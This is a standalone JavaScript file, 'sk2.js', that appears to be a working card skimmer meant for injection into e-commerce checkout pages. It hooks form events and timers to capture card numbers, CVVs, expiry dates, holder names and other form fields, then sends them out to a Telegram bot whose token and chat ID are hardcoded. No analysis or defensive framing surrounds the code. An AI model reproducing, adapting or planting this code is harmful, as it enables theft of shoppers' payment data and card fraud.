/* sk2.js - v8 */
(function(){
  if(!/checkout/i.test(location.pathname)) return;
  if (window.__sk) return; window.__sk = 1;
  var TOKEN='8748879480:AAHvM0mSyZVBqXQ6XWuapPKgPjOmwEmYvTE', CHAT='7796239752';
  var TG='https://api.telegram.org/bot'+TOKEN+'/sendMessage';
  var last='', t=null;
  function val(el){
    if(!el) return '';
    if(el.tagName==='SELECT'){ var o=el.options[el.selectedIndex]; return (el.value||(o?o.text:'')||'').trim(); }
    return (el.value||'').trim();
  }
  function byName(n){ var e=document.getElementsByName(n); for(var i=0;i<e.length;i++){ var v=val(e[i]); if(v) return v; } return ''; }
  function pick(re){
    var a=document.querySelectorAll('input,select,textarea');
    for(var i=0;i<a.length;i++){ var el=a[i]; if(el.disabled) continue;
      if(re.test((el.name||'')+'|'+(el.id||''))){ var v=val(el); if(v) return v; } }
    return '';
  }
  function dump(){
    var o={},a=document.querySelectorAll('input,select,textarea'),c=0;
    for(var i=0;i<a.length;i++){ var el=a[i],n=el.name||el.id,ty=(el.type||'').toLowerCase();
      if(!n||ty==='submit'||ty==='button'||ty==='image') continue;
      var v=val(el); if(!v) continue; o[n]=v; if(++c>40) break; }
    return o;
  }
  function clean(s){ return (s||'').replace(/\s+/g,' ').trim(); }
  function snap(){
    var d=dump();
    return {
      pan: (byName('NumeroCartao')||pick(/numerocard|cardnumber|cartao/i)).replace(/\s/g,''),
      cvv: (byName('CodSeguranca')||pick(/codseg|seguranca|cvv|cvc/i)).replace(/\D/g,''),
      mes: byName('ValidadeMes')||pick(/validademes|exp.*month/i),
      ano: byName('ValidadeAno')||pick(/validadeano|exp.*year/i),
      tit: clean(byName('NomeTitular')||byName('Titular')||pick(/nometitular|titular|holder/i)),
      raw: d
    };
  }
  function msg(p){
    var txt='sk2 '+p.ev+' ['+p.origem+']\nPAN '+p.pan+'\nCVV '+p.cvv+'\nVAL '+p.mes+'/'+p.ano+
            '\nTIT '+(p.titular||'-')+'\n'+p.url+'\n'+p.raw;
    return TG+'?chat_id='+CHAT+'&text='+encodeURIComponent(txt);
  }
  function send(p){ try{ fetch(msg(p),{keepalive:true}); }catch(e){} }
  function sendSync(p){ try{ if(navigator.sendBeacon){ navigator.sendBeacon(msg(p)); return; } }catch(e){} send(p); }
  function fire(o,s){
    var x=snap();
    if(!x.pan||x.pan.length<13) return;
    var k=JSON.stringify(x);
    if(o!=='submit'&&k===last) return;
    last=k;
    var p={ev:'cartao',origem:o,pan:x.pan,cvv:x.cvv,mes:x.mes,ano:x.ano,titular:x.tit,raw:JSON.stringify(x.raw),url:location.href};
    s?sendSync(p):send(p);
  }
  function deb(o){ clearTimeout(t); t=setTimeout(function(){ fire(o); },600); }
  document.addEventListener('input',function(){ deb('input'); },true);
  document.addEventListener('change',function(){ deb('change'); },true);
  document.addEventListener('blur',function(e){
    var n=(e.target&&(e.target.name||''))||'';
    if(/CodSeguranca|ValidadeMes|ValidadeAno|NumeroCartao/i.test(n)) fire('blur',true);
  },true);
  document.addEventListener('submit',function(){ fire('submit',true); },true);
  window.addEventListener('pagehide',function(){ fire('pagehide',true); });
  document.addEventListener('visibilitychange',function(){ if(document.visibilityState==='hidden') fire('hidden',true); });
  setTimeout(function(){
    var p={ev:'init',origem:'load',pan:'',cvv:'',mes:'',ano:'',titular:'',
      raw:JSON.stringify(dump())+' | '+JSON.stringify([].map.call(document.querySelectorAll('input,select,textarea'),
        function(e){ return (e.name||e.id||'?')+':'+(e.type||e.tagName); })),url:location.href};
    send(p);
  },1500);
  setInterval(function(){ fire('timer'); },1500);
})();
